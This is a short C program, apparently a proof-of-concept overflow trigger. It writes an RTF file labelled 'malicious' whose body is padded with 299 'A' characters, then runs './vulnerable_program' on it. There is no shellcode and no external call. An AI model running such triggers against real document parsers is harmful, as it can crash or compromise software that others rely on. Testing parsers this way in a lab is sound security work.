#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int main() {
    // Create a malicious RTF file with excessive data
    const char *malicious_rtf = "{\\rtf1\\ansi\\ansicpg1252\\deff0\\nouicompat\\deflang1033\n"
                                 "{\\fonttbl{\\f0\\fnil\\fcharset0 Calibri;}}\n"
                                 "{\\*\\generator Riched20 10.0.18362;}\\viewkind4\\uc1 \n"
                                 "\\pard\\fs22\\lang9 ";
    char buffer[300]; // Buffer larger than the original example
    memset(buffer, 'A', sizeof(buffer) - 1);
    buffer[sizeof(buffer) - 1] = '\0';

    FILE *file = fopen("malicious.rtf", "w");
    if (file) {
        fprintf(file, "%s%s\n", malicious_rtf, buffer);
        fclose(file);
    }

    // Run the vulnerable program with the malicious RTF file
    system("./vulnerable_program malicious.rtf");
    return 0;
}
